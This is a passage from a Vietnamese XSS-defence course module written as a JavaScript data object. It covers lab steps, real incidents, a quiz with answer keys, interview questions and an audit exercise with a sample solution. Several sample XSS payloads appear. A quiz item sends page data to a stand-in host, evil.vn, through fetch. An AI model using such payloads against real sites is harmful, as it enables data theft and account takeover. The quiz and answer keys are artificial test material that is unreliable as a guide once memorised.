        truth: 'Sai! Một là nếu Backend trả thiếu header `X-Content-Type-Options: nosniff` hoặc đặt nhầm `Content-Type: text/html`, trình duyệt có thể tự diễn giải JSON thành HTML. Hai là dữ liệu JSON bẩn trả về nếu Frontend lỡ đổ vào `innerHTML` hay `href` vẫn gây Stored/DOM XSS bình thường — bảo mật là trách nhiệm chung của cả chuỗi!',
      },
      {
        myth: 'Chỉ cần dùng HTTPS là chống được XSS.',
        truth: 'HTTPS chỉ mã hóa đường truyền giữa trình duyệt và server để chống nghe lén ở giữa (MITM). Kẻ tấn công gửi payload `<script>` qua chính kết nối HTTPS hợp lệ và server trả mã độc về cho nạn nhân cũng qua HTTPS hợp lệ — HTTPS không hề ngăn được XSS!',
      },
      {
        myth: 'Trang Admin nội bộ ít người dùng nên không cần lo chống XSS.',
        truth: 'Đây là cái bẫy **Blind XSS** cực kỳ phổ biến! Dữ liệu từ khách hàng bên ngoài (tên khách, ghi chú giao hàng, User-Agent, tiêu đề phiếu hỗ trợ) được hiển thị ngay trong Dashboard Admin. Nếu Dashboard không escape, mã độc chạy ngay với quyền Super Admin cao nhất!',
      },
    ],
    references: [
      { label: 'OWASP — Cross Site Scripting Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' },
      { label: 'MDN Web Docs — Content Security Policy (CSP)', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP' },
      { label: 'web.dev — Mitigate cross-site scripting (XSS) with a strict CSP', url: 'https://web.dev/articles/strict-csp' },
      { label: 'DOMPurify — Official GitHub Repository & Security Notes', url: 'https://github.com/cure53/DOMPurify' },
    ],
  },
  realWorld: [
    {
      app: 'Samy Worm (MySpace)',
      tag: 'Stored XSS tự nhân bản',
      title: '1 lỗ hổng Stored XSS lây nhiễm cho hơn 1 triệu tài khoản chỉ trong 20 giờ!',
      story:
        'Năm 2005, lập trình viên Samy Kamkar phát hiện bộ lọc HTML tự chế của MySpace cho phép chèn JavaScript thông qua cú pháp lắt léo trong thuộc tính CSS. Anh chèn một đoạn mã nhỏ vào trang hồ sơ cá nhân với 2 hành động tự động mỗi khi ai đó ghé xem: (1) tự kết bạn với Samy kèm dòng chữ *"but most of all, samy is my hero"*, và (2) **tự sao chép chính đoạn mã độc đó vào hồ sơ của người xem**. Chỉ sau chưa đầy 20 giờ, hơn 1.000.000 tài khoản bị lây nhiễm theo cấp số nhân, khiến MySpace phải tắt toàn bộ hệ thống khẩn cấp. Sự cố lịch sử này chứng minh mọi bộ lọc blacklist tự viết đều sẽ bị vượt qua và trực tiếp thúc đẩy chuẩn CSP cùng các thư viện sanitizer như DOMPurify.',
      takeaway: 'Một lỗ hổng Stored XSS ở khu vực công cộng có thể biến thành sâu mạng (XSS Worm) lan truyền trong vài phút — không bao giờ tự viết bộ lọc HTML bằng regex.',
    },
    {
      app: 'Sàn thương mại điện tử & Hệ thống đánh giá sản phẩm (Shopee / Tiki / Lazada)',
      tag: 'Rich Text & Ảnh đại diện',
      title: 'Cách các sàn TMĐT xử lý hàng triệu mô tả sản phẩm và bình luận mỗi ngày mà không dính XSS',
      story:
        'Trên các sàn thương mại điện tử lớn tại Việt Nam, nhà bán hàng cần soạn mô tả sản phẩm có định dạng (in đậm, danh sách, bảng thông số) trong khi hàng triệu người mua gửi bình luận và ảnh đánh giá mỗi ngày. Kiến trúc phòng thủ chuẩn luôn tách rõ 3 lớp: (1) Bình luận người mua bị ép là văn bản thuần 100% (`textContent` / React auto-escape); (2) Mô tả sản phẩm Rich Text được sanitize nghiêm ngặt bằng allow-list thẻ HTML ở cả Backend lẫn Frontend trước khi render; (3) Toàn bộ ảnh/file người dùng tải lên được chuyển đổi lại sang định dạng ảnh raster sạch và phục vụ trên một domain CDN riêng biệt hoàn toàn với domain đăng nhập và thanh toán.',
      takeaway: 'Tách domain lưu file user upload (User-Generated Content) khỏi domain chứa Cookie đăng nhập là nguyên tắc kiến trúc sống còn.',
    },
    {
      app: 'British Airways & chuỗi tấn công Magecart (Supply-Chain XSS)',
      tag: 'Third-party Script & CSP',
      title: '22 dòng JavaScript độc hại trên trang thanh toán đánh cắp 380.000 thẻ tín dụng',
      story:
        'Trong sự cố rò rỉ dữ liệu nổi tiếng của British Airways (bị phạt 20 triệu bảng Anh theo GDPR), nhóm tấn công Magecart đã chèn vỏn vẹn 22 dòng JavaScript vào một thư viện JS dùng chung trên trang thanh toán. Mỗi khi hành khách nhập số thẻ tín dụng và bấm Thanh toán, đoạn mã độc lặng lẽ sao chép toàn bộ thông tin thẻ rồi gửi về tên miền giả mạo có tên gần giống hãng bay. Nếu trang thanh toán áp dụng **Strict CSP** giới hạn chặt `connect-src` (chỉ cho gửi dữ liệu tới đúng API ngân hàng) và **Subresource Integrity (SRI)** cho file JS ngoài, dữ liệu thẻ đã không thể lọt ra ngoài!',
      takeaway: 'CSP không chỉ giới hạn `script-src` mà còn dùng `connect-src` để chặn mã độc tuồn dữ liệu ra domain lạ của hacker.',
    },
  ],
  lab: {
    folderPath: 'labs/m10-01-xss-escape',
    summary:
      'Thực hành trực tiếp trên trình duyệt (DevTools Console), PowerShell (`curl.exe` + Node.js) và **XSS Interactive Demo** ngay bên trên để chứng kiến `innerHTML` kích hoạt payload, `textContent` vô hiệu hóa nó, kiểm thử Allow-list URL và soi header `Content-Security-Policy` của các website thực tế.',
    tools: ['Trình duyệt (DevTools Console F12)', 'PowerShell (Windows 10/11)', 'Node.js', 'curl.exe'],
    steps: [
      {
        title: 'Bước 1: Chứng kiến `textContent` vô hiệu hóa payload `<img onerror>` ngay trong DevTools Console',
        instruction:
          'Mở một tab trình duyệt trống (`about:blank`) → nhấn F12 chọn tab **Console** → dán đoạn JavaScript bên dưới rồi nhấn Enter. Quan sát thấy trình duyệt tự chuyển `<` và `>` thành HTML entities nên hàm độc hại KHÔNG hề chạy.',
        command:
          'const payload = \'<img src=x onerror="console.error(\\\'XSS DA CHAY!\\\')">\'; const safeBox = document.createElement("div"); safeBox.textContent = payload; document.body.append(safeBox); console.log("HTML da escape:", safeBox.innerHTML);',
        expectedOutput:
          'HTML da escape: &lt;img src=x onerror="console.error(\'XSS DA CHAY!\')"&gt;',
        tip: 'Tuyệt đối đừng thử chạy payload lạ từ người không tin cậy trong Console của trang bạn đang đăng nhập (Self-XSS)! Luôn thực hành trên tab `about:blank` trống.',
      },
      {
        title: 'Bước 2: So sánh nhanh với `innerHTML` trên chính tab `about:blank`',
        instruction:
          'Vẫn trên tab `about:blank`, chạy đoạn mã dưới đây dùng `innerHTML` với cùng payload trên để thấy sự khác biệt chết người giữa `textContent` và `innerHTML`.',
        command:
          'const badBox = document.createElement("div"); badBox.innerHTML = \'<img src=x onerror="console.warn(\\\'CANH BAO: XSS kich hoat qua innerHTML!\\\')">\'; document.body.append(badBox);',
        expectedOutput:
          'CANH BAO: XSS kich hoat qua innerHTML!',
      },
      {
        title: 'Bước 3: Viết và kiểm thử hàm Allow-list URL chặn `javascript:` trên PowerShell + Node.js',
        instruction:
          'Mở Windows PowerShell và chạy lệnh Node.js sau để kiểm thử 4 URL (bao gồm cả bẫy khoảng trắng và viết hoa/thường lẫn lộn mà regex sơ sài hay bỏ sót).',
        command:
          'node -e "const isSafe=u=>{try{return [\'http:\',\'https:\'].includes(new URL(u.trim()).protocol);}catch{return false;}};[\'https://shop.vn\',\'http://example.com\',\'javascript:alert(1)\',\'  JaVaScRiPt:alert(1)\'].forEach(u=>console.log(u,\'=>\',isSafe(u)));"',
        expectedOutput: `https://shop.vn => true
http://example.com => true
javascript:alert(1) => false
  JaVaScRiPt:alert(1) => false`,
      },
      {
        title: 'Bước 4: Dùng `curl.exe` soi thật header `Content-Security-Policy` của GitHub trên Windows',
        instruction:
          'Trong Windows PowerShell, dùng `curl.exe -sI` (nhớ có đuôi `.exe` vì bare `curl` trên PowerShell là alias của `Invoke-WebRequest`) để xem chính sách CSP thật mà GitHub gửi xuống trình duyệt để bảo vệ hàng trăm triệu lập trình viên.',
        command: 'curl.exe -sI https://github.com | Select-String -Pattern "content-security-policy|x-content-type-options"',
        expectedOutput: `content-security-policy: default-src 'none'; base-uri 'self'; child-src github.githubassets.com ...; script-src github.githubassets.com; object-src 'none' ...
x-content-type-options: nosniff`,
        tip: 'Để ý `default-src \'none\'` và `object-src \'none\'` của GitHub: nguyên tắc "mặc định chặn tất cả, chỉ mở đúng nguồn tin cậy"!',
      },
    ],
    reflectionQuestions: [
      'Tại sao cờ `HttpOnly` trên Session Cookie KHÔNG ngăn được hoàn toàn hậu quả của XSS, mà chỉ là lớp giảm nhẹ thiệt hại?',
      'Nếu hệ thống cần lưu tên khách hàng như `O\'Brien & <Co>` vào Database, vì sao ta nên lưu nguyên gốc rồi mới Output Encode lúc render HTML thay vì escape ngay lúc lưu vào DB?',
      'Giả sử ứng dụng của bạn có khung soạn thảo bài viết (Bold, Italic, Link, Bảng) cần lưu HTML, bạn sẽ phối hợp những biện pháp nào để vừa hiển thị đẹp vừa chống XSS?',
      'Tại sao `Content-Security-Policy` nên được triển khai trước ở chế độ `Content-Security-Policy-Report-Only` trên Production trước khi chuyển sang chặn thật?',
    ],
  },
  quiz: [
    {
      id: 'm10-01-q1',
      kind: 'single',
      prompt: 'Điểm khác biệt cốt lõi giữa **Stored XSS** và **Reflected XSS** là gì?',
      options: [
        'Stored XSS lưu mã độc trong DB và chạy với mọi người xem; Reflected XSS nằm trong URL/request và chỉ chạy khi bấm link đó',
        'Stored XSS chỉ khai thác được các ô nhập liệu lưu trong `localStorage` của trình duyệt; Reflected XSS chỉ xuất hiện trên máy chủ phản hồi JSON',
        'Reflected XSS nguy hiểm hơn vì mã độc chạy thẳng trên CPU máy chủ cơ sở dữ liệu; Stored XSS chỉ làm thay đổi tạm thời giao diện CSS của trình duyệt',
        'Stored XSS chỉ ảnh hưởng người dùng đã bật Cookie `SameSite=None`; Reflected XSS có thể vượt qua lớp mã hóa TLS để đọc trực tiếp mật khẩu gốc',
      ],
      correctIndex: 0,
      explanation:
        'Stored XSS (Persistent) lưu mã độc ngay trong hệ thống (như bình luận sản phẩm) nên tự động tấn công hàng loạt nạn nhân không cần lừa họ bấm link lạ. Reflected XSS chỉ phản xạ lại từ URL/request trong 1 lần mở link.',
    },
    {
      id: 'm10-01-q2',
      kind: 'single',
      prompt: 'Phương pháp phòng thủ ĐÚNG GỐC để hiển thị một chuỗi văn bản bình thường của người dùng lên DOM mà không bị XSS là gì?',
      options: [
        'Dùng `element.innerHTML = userInput.replace("<script>", "")` kết hợp lọc bỏ cặp thẻ `<iframe>` phổ biến',
        'Dùng `element.textContent = userInput` hoặc Output Encoding theo đúng ngữ cảnh HTML',
        'Gắn bộ lọc Regex ở ô nhập liệu để chặn từ khóa `alert`, `document.cookie` và chuỗi `onerror` trước khi gửi lên server',
        'Mã hóa chuỗi nhập vào sang Base64 ở Backend rồi giải mã ngược lại ngay trước khi gán vào thuộc tính `innerHTML`',
      ],
      correctIndex: 1,
      explanation:
        '`textContent` (và cơ chế mặc định `{text}` của React/Vue) không bao giờ phân tích cú pháp HTML nên miễn nhiễm hoàn toàn với HTML/JS injection. Blacklist `.replace("<script>", "")` cực dễ bị bypass bằng `<img src=x onerror=...>` hay `<ScRiPt>`.',
    },
    {
      id: 'm10-01-q3',
      kind: 'incident',
      context:
        'Một trang web viết bằng React 18 KHÔNG hề dùng `dangerouslySetInnerHTML`, nhưng cho phép người dùng dán link trang cá nhân vào hồ sơ rồi hiển thị `<a href={user.website}>Trang cá nhân</a>`. Nhân viên kiểm duyệt bấm vào hồ sơ một tài khoản lạ thì bị đánh cắp ngay quyền truy cập!',
      prompt: 'Lỗ hổng XSS xảy ra bằng cách nào và sửa thế nào cho triệt để?',
      options: [
        'Do React 18 chỉ tự escape nội dung văn bản trong thẻ `<div>` mà bỏ qua hoàn toàn các thuộc tính chuỗi bên trong thẻ `<a>`',
        'Hacker nhập URL `javascript:...` → cần kiểm tra `new URL(url).protocol` chỉ cho phép `http:` và `https:`',
        'Do thiếu cặp thuộc tính `target="_blank" rel="noopener noreferrer"` nên tab ngoài đọc ngược được `localStorage` của trang quản trị',
        'Do React không chặn ký tự dấu nháy kép trong `href` nên cần chạy hàm `encodeURIComponent()` bọc toàn bộ đường dẫn trước khi gắn',
      ],
      correctIndex: 1,
      explanation:
        'HTML escaping không chặn được URI scheme `javascript:...` bên trong thuộc tính `href` vì chuỗi đó không hề chứa `<` hay `>`. Bắt buộc kiểm tra `protocol` nằm trong allow-list `http:` / `https:`.',
    },
    {
      id: 'm10-01-q4',
      kind: 'incident',
      context:
        'Một sàn TMĐT nhận báo cáo bảo mật: khách hàng nhập tên người nhận hàng là `<img src=x onerror="fetch(\'https://evil.vn/p?d=\'+btoa(document.body.innerText))">`. Trên app khách hàng hiển thị bình thường (đã escape), nhưng sáng hôm sau toàn bộ danh sách đơn hàng trong trang Quản trị nội bộ (Admin Portal) bị gửi ra ngoài!',
      prompt: 'Đây là dạng tấn công gì và bài học kiến trúc rút ra là gì?',
      options: [
        'Blind XSS (biến thể Stored XSS nổ tại trang nội bộ); trang Admin/CRM cũng cần Output Encoding + CSP chặt',
        'Second-Order SQL Injection khiến payload nằm yên trong DB rồi tự xuất dữ liệu đơn hàng khi nhân viên Admin mở bảng điều khiển',
        'Cross-Site Request Forgery (CSRF) lợi dụng phiên đăng nhập của nhân viên quản trị khi họ mở hồ sơ khách hàng trong cùng trình duyệt',
        'Lỗi cấu hình CORS lỏng lẻo trên cổng API nội bộ khiến trình duyệt của Admin tự động gửi danh sách đơn hàng ra tên miền bên ngoài',
      ],
      correctIndex: 0,
      explanation:
        'Trong Blind XSS, payload đi qua trang công khai một cách vô hại nhưng bùng nổ khi được render trên trang Admin/CSKH nội bộ không escape — thường gây hậu quả nghiêm trọng nhất vì chạy ngay dưới quyền quản trị viên!',
    },
    {
      id: 'm10-01-q5',
      kind: 'single',
      prompt: 'Khi một website ĐÃ có lỗi XSS, cờ `HttpOnly` trên Session Cookie giúp bảo vệ điều gì (và KHÔNG ngăn được điều gì)?',
      options: [
        'Ngăn trình duyệt thực thi mọi đoạn mã JavaScript không có nguồn gốc cùng domain nên vô hiệu hóa triệt để cả XSS lẫn CSRF',
        'Chặn JS đọc `document.cookie` để trộm phiên, nhưng KHÔNG chặn JS gọi API thay user trong tab đang mở',
        'Tự động chuyển mọi lời gọi `innerHTML` có chứa thẻ `<script>` sang chế độ văn bản thuần trước khi gửi Cookie lên máy chủ',
        'Mã hóa giá trị Cookie bằng khóa bí mật của trình duyệt và ngăn mọi yêu cầu `fetch()` đính kèm Cookie trong suốt phiên làm việc',
      ],
      correctIndex: 1,
      explanation:
        '`HttpOnly` khóa quyền đọc `document.cookie` để ngăn đánh cắp chìa khóa phiên dài hạn (Session Hijacking từ xa), nhưng mã độc XSS vẫn chạy cùng Origin nên vẫn gọi được `fetch("/api/...")` trong lúc nạn nhân còn mở trang.',
    },
    {
      id: 'm10-01-q6',
      kind: 'single',
      prompt: 'Header `Content-Security-Policy` (CSP) nào dưới đây thực sự phát huy tác dụng chống XSS mạnh mẽ?',
      options: [
        '`Content-Security-Policy: default-src \'self\'; script-src * \'unsafe-inline\'` (mở rộng để không làm vỡ script bên thứ ba)',
        '`Content-Security-Policy: default-src \'self\'; script-src \'self\' \'nonce-a9F2kL8x\'; object-src \'none\'; base-uri \'self\'`',
        '`Content-Security-Policy: default-src \'self\'; script-src \'self\' \'unsafe-inline\' \'unsafe-eval\'; object-src \'self\'`',
        '`Content-Security-Policy: default-src https:; script-src https: \'unsafe-inline\'` (chặn toàn bộ mã độc chạy qua kết nối HTTP)',
      ],
      correctIndex: 1,
      explanation:
        'Chính sách CSP mạnh phải KHÔNG có `\'unsafe-inline\'` và dùng `nonce` ngẫu nhiên mỗi request (kèm `object-src \'none\'` và `base-uri \'self\'`). Nếu có `\'unsafe-inline\'`, mọi thẻ `<script>` do hacker chèn vào HTML vẫn chạy bình thường!',
    },
  ],
  interview: [
    {
      question:
        'Nếu một hệ thống cần lưu tên người dùng như `O\'Brien & <Co>` vào Database, bạn nên HTML-escape nó LÚC LƯU vào DB (Input) hay LÚC HIỂN THỊ ra HTML (Output)?',
      answer:
        'Luôn validate kiểu/độ dài lúc nhập, lưu **dữ liệu gốc sạch** vào Database, và thực hiện **Context-aware Output Encoding ngay lúc hiển thị**! Lý do: cùng một bản ghi `O\'Brien & <Co>` có thể xuất ra nhiều đầu ra khác nhau — trang HTML cần `&lt;`, JSON API cần giữ nguyên chữ gốc, còn App Mobile iOS/Android, thông báo SMS hay file Excel nếu nhận dữ liệu bị escape sẵn thành `&amp;` sẽ hiển thị sai xấu xí. Hơn nữa, mỗi ngữ cảnh (HTML body, Attribute, URL, JS) cần quy tắc escape hoàn toàn khác nhau.',
    },
    {
      question:
        'Tại sao trong ứng dụng SPA hiện đại, các kỹ sư bảo mật khuyên nên lưu phiên đăng nhập trong Cookie `HttpOnly` thay vì lưu JWT trong `localStorage`?',
      answer:
        '`localStorage` có thể bị đọc bởi BẤT KỲ đoạn JavaScript nào chạy trên cùng Origin — bao gồm cả mã độc XSS hoặc một thư viện quảng cáo/npm bên thứ 3 bị cài mã độc. Chỉ 1 dòng `localStorage.getItem("token")` là kẻ tấn công lấy sạch Refresh Token và chiếm tài khoản vĩnh viễn từ máy riêng của hắn. Ngược lại, Cookie `HttpOnly; Secure; SameSite=Lax` bị trình duyệt khóa cứng khỏi `document.cookie`, giảm mạnh thiệt hại khi chẳng may có XSS (tất nhiên ta vẫn phải kết hợp chống CSRF khi dùng Cookie).',
    },
    {
      question:
        'Nếu đội sản phẩm yêu cầu cho phép người dùng upload file `.svg` làm ảnh đại diện hoặc biểu tượng, có rủi ro XSS nào không và bạn sẽ thiết kế an toàn ra sao?',
      answer:
        'Có! File `.svg` thực chất là mã XML hỗ trợ nhúng trực tiếp `<script>` và các event handler như `<svg onload="alert(1)">`. Nếu mở trực tiếp file SVG đó trên cùng Origin ứng dụng (`https://shop.vn/uploads/a.svg`), trình duyệt sẽ thực thi JavaScript ngay dưới Origin `shop.vn` (Stored XSS). Giải pháp: (1) Tốt nhất chỉ chấp nhận ảnh raster (PNG/JPEG/WebP) và re-encode ảnh ở backend; (2) Nếu bắt buộc hỗ trợ SVG, phải sanitize bằng DOMPurify/SVG sanitizer, phục vụ từ một **domain tách biệt hoàn toàn** (như `cdn-ugc.net` không chia sẻ Cookie với `shop.vn`), và đính kèm `Content-Security-Policy: sandbox` + `X-Content-Type-Options: nosniff`.',
    },
  ],
  deliverable: {
    title: 'Kiểm toán & vá 4 lỗ hổng XSS trong một trang diễn đàn nhỏ + thiết kế CSP',
    brief: `Một trang diễn đàn công nghệ đang có 4 đoạn code sau trên Production:
1) Trang tìm kiếm (Express): \`res.send("<h1>Kết quả cho: " + req.query.q + "</h1>")\`
2) Ô bài viết Rich Text (React): \`<div dangerouslySetInnerHTML={{ __html: post.body }} />\`
3) Nút liên kết ngoài (React): \`<a href={user.blogUrl}>Blog của tôi</a>\`
4) Nhúng state SSR trong HTML: \`<script>window.__USER__ = \${JSON.stringify(user)}</script>\`

Hãy trình bày báo cáo kiểm toán gồm:
- Phân loại đúng từng lỗ hổng XSS và viết 1 payload kiểm thử vô hại cho từng chỗ.
- Viết lại code vá chuẩn Production cho cả 4 chỗ.
- Đề xuất bộ header phòng thủ chiều sâu (\`Set-Cookie\`, \`Content-Security-Policy\`, \`X-Content-Type-Options\`).`,
    rubric: [
      '25% Phân loại đúng cả 4 chỗ: (1) Reflected XSS, (2) Stored XSS, (3) Stored/DOM XSS qua `javascript:` URI, (4) SSR JSON-in-Script Injection (`</script>`)',
      '30% Viết payload khai thác thử chính xác cho từng ngữ cảnh (đặc biệt chỗ 3 không dùng `<` `>` và chỗ 4 dùng `</script>`)',
      '25% Vá chuẩn từng chỗ: HTML escape/template engine cho (1), DOMPurify cho (2), allow-list `http:/https:` cho (3), escape `<` thành `\\u003c` cho (4)',
      '20% Đề xuất bộ header phòng thủ chiều sâu chuẩn: `HttpOnly; Secure; SameSite=Lax`, CSP có `nonce` (KHÔNG chứa `unsafe-inline`), `X-Content-Type-Options: nosniff`',
    ],
    sampleSolution: `- **1) Reflected XSS (Express):**
  - *Payload thử:* \`/search?q=<img src=x onerror=console.log(1)>\`
  - *Cách vá:* Dùng template engine tự escape (ví dụ EJS \`<%= q %>\`) hoặc viết hàm escape chuẩn (\`&\`, \`<\`, \`>\`, \`"\`, \`'\`) trước khi chèn vào HTML.
- **2) Stored XSS (Rich Text React):**
  - *Payload thử:* \`<p>Chào bạn</p><img src=x onerror=alert(1)>\`
  - *Cách vá:* Dùng \`DOMPurify.sanitize(post.body, { USE_PROFILES: { html: true } })\` ở cả bước lưu Backend (hoặc trước khi render Frontend).
- **3) \`javascript:\` URI XSS (Link hồ sơ):**
  - *Payload thử:* \`blogUrl = "  javascript:alert(1)"\`
  - *Cách vá:* Dùng \`new URL(url.trim()).protocol\` và chỉ chấp nhận \`['http:', 'https:']\`, ngược lại fallback về \`'#'\`.
- **4) SSR Script Breakout XSS:**
  - *Payload thử:* Tên user chứa \`</script><script>alert(1)</script>\`
  - *Cách vá:* Escape ký tự \`<\` (và \`>\`, \`/\`) trong JSON thành \`\\u003c\` bằng \`JSON.stringify(user).replace(/</g, '\\\\u003c')\` hoặc dùng thư viện \`serialize-javascript\`.
- **5) Bộ Header Phòng thủ Chiều sâu:**
  - \`Set-Cookie: sid=...; Path=/; HttpOnly; Secure; SameSite=Lax\`
  - \`Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-<random-per-request>' 'strict-dynamic'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'\`
  - \`X-Content-Type-Options: nosniff\``,
  },
  viva: [
    {
      role: 'Tech Lead',
      question:
        'Đội sản phẩm bảo: "Form này chỉ dành cho nhân viên nội bộ nhập và chỉ hiển thị ở trang Admin, cần gì mất công chống XSS với bật CSP?". Bạn phản biện sao cho thuyết phục?',
      expectedPoints:
        'Chỉ ra 2 rủi ro chí mạng: (1) **Blind XSS** — dữ liệu từ khách hàng ngoài (tên khách, ghi chú đơn hàng, tiêu đề ticket, User-Agent) thường chảy vào đúng trang Admin đó; nếu Admin không escape, mã độc sẽ chạy ngay dưới quyền Super Admin cao nhất; (2) **Rủi ro nội bộ & chuỗi cung ứng** — 1 nhân viên bị lộ tài khoản hoặc 1 extension/thư viện cũ cũng có thể leo thang toàn hệ thống. Chi phí bật auto-escape và CSP là rất nhỏ so với thiệt hại mất toàn bộ dữ liệu khách hàng.',
    },
    {
      role: 'Security Lead',
      question:
        'Tại sao nếu cấu hình `Content-Security-Policy: script-src \'self\' \'unsafe-inline\'` thì gần như mất sạch tác dụng chống XSS?',
      expectedPoints:
        'Từ khóa `\'unsafe-inline\'` cho phép trình duyệt thực thi TẤT CẢ các thẻ `<script>...</script>` viết trực tiếp trong HTML và các thuộc tính sự kiện như `onerror=...`, `onload=...` — chính là con đường phổ biến nhất của XSS! Muốn CSP thực sự chặn XSS, phải loại bỏ `\'unsafe-inline\'` và dùng `\'nonce-<random>\'` (sinh mới mỗi request) kết hợp `\'strict-dynamic\'` và `object-src \'none\'`.',
    },
    {
      role: 'SRE / Vận hành',
      question:
        'Hệ thống thương mại điện tử cũ đang có hơn 50 trang với nhiều inline script rải rác. Nếu bật cứng CSP ngay hôm nay sẽ làm sập giỏ hàng của khách! Bạn lập kế hoạch triển khai CSP lên Production thế nào để không gây downtime?',
      expectedPoints:
        'Triển khai theo 4 pha an toàn (Zero-downtime rollout): (1) Bật header `Content-Security-Policy-Report-Only` cùng `report-uri` / `report-to` để trình duyệt KHÔNG chặn script mà chỉ gửi telemetry các chỗ vi phạm về hệ thống log (Sentry/ELK); (2) Phân tích báo cáo 1–2 tuần để liệt kê hết script hợp lệ, chuyển inline script ra file rời hoặc gắn `nonce` động ở server/edge; (3) Siết CSP thật theo kiểu Canary (bật trên 1% → 10% → 100% traffic) với nút rollback nhanh ở Nginx/CDN; (4) Duy trì cảnh báo khi lượng `csp-report` tăng đột biến để phát hiện sớm nỗ lực tấn công XSS thật.',
    },
  ],
};
